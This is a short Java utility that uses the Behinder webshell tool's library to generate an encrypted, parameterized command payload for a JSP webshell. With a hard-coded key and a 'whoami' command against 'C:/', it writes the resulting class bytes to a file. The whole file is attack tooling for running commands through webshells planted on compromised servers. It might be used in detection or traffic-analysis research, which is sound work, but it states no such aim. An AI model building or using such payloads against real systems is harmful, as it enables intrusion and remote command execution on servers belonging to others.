import net.rebeyond.behinder.core.CustomCryptor;
import net.rebeyond.behinder.core.Params;
import java.util.*;

public class DumpCmd {
    public static void main(String[] a) throws Exception {
        CustomCryptor cc = new CustomCryptor(41, "e45e329feb5d925b");
        Map<String, String> params = new LinkedHashMap<String, String>();
        params.put("cmd", "whoami");
        params.put("path", "C:/");
        byte[] bincls = Params.getParamedClass(a[0], params, cc.getTransProtocol("jsp"));
        java.nio.file.Files.write(java.nio.file.Paths.get(a[1]), bincls);
        System.out.println("paramed " + a[0] + " len=" + bincls.length);
    }
}
